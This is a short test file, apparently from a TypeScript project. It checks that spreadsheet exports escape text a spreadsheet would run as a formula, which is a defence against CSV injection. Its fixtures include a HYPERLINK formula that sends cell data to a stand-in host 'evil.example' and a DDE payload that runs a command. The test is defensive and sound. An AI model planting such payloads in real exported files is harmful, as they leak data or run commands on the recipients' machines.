import assert from 'node:assert/strict';
import test from 'node:test';
import { csvLine, sheetLine } from '../../src/lib/screens/rows';
import { sheetOf } from '../../src/lib/screens/sheet';

const formulas = [
  '=HYPERLINK("https://evil.example/"&A1,"Details")',
  "+cmd|' /C calc'!A0",
  '-cmd()',
  '@SUM(1+1)',
  '\t=1+1',
  '\r=1+1',
  '＝1+A1',
];
const plain = [
  '-5.25',
  '+1 (202) 555-0100',
  '-1e-7',
  '-',
  '-$1,200',
  '-Infinity',
  'a=b',
  '',
  '2026-01-02',
];

test('text that a spreadsheet would run as a formula is saved as text', () => {
  const column = { name: '=1+A1', label: 'x' };
  for (const text of formulas) assert.match(sheetLine([text]), /^"?'/, JSON.stringify(text));
  for (const text of plain) assert.equal(sheetLine([text]), csvLine([text]));
  assert.equal(sheetLine([-5, { $number: '-9007199254740993' }]), '-5,-9007199254740993');
  /* What an assistant reads is not a spreadsheet, and keeps the publisher's text. */
  assert.equal(csvLine(['@SUM(1+1)']), '@SUM(1+1)');
  return sheetOf([{ [column.name]: '=2+2' }], [column] as never)
    .text()
    .then((file) => assert.equal(file.replace('\uFEFF', ''), "'=1+A1\r\n'=2+2\r\n"));
});
